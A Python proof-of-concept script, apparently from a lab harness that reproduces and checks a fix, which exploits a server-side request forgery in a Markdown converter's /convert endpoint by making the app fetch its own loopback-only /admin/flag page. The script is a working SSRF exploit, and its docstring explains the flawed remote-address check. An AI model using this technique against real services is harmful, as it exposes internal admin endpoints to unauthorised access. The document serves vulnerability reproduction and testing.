"""Single-target three-state PoC: SSRF on ``POST /convert`` reaches the loopback-only
admin asset.

Targets only the lab URL passed as ``argv[1]`` (the run's loopback edge). The Markdown
converter fetches any URL the user supplies (``urllib.request.urlopen(url)``) and renders
the body back. ``/admin/flag`` authorises by ``request.remote_addr == '127.0.0.1'`` alone,
so a request the server makes to *itself* passes that check. Submitting
``url=http://127.0.0.1/admin/flag`` makes the app fetch its own admin page and render the
asset into the converter output.

The observable side effect: the response body contains the per-run flag
(``ARES_RUN_FLAG``). On the fix the fetch goes through ``safe_fetch.fetch``, which refuses
every non-public (loopback) address, so the body holds no flag. The flag VALUE is never
printed; only a verdict word is. Verdict: last stdout line + matching exit code.
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

base = sys.argv[1].rstrip("/")
flag = os.environ["ARES_RUN_FLAG"]

# SSRF: the app fetches its own loopback admin endpoint; remote_addr is then 127.0.0.1.
ssrf_url = "http://127.0.0.1/admin/flag"


def convert(url: str) -> tuple[int, str]:
    body = urllib.parse.urlencode({"url": url}).encode("utf-8")
    req = urllib.request.Request(base + "/convert", data=body, method="POST")
    try:
        resp = urllib.request.urlopen(req, timeout=20)
        return resp.getcode(), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:  # a 4xx/5xx still carries a body
        return exc.code, exc.read().decode("utf-8", "replace")


try:
    _code, text = convert(ssrf_url)
except Exception:  # the app did not answer (connection refused / reset / timeout)
    print("inconclusive")
    sys.exit(2)

if flag in text:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
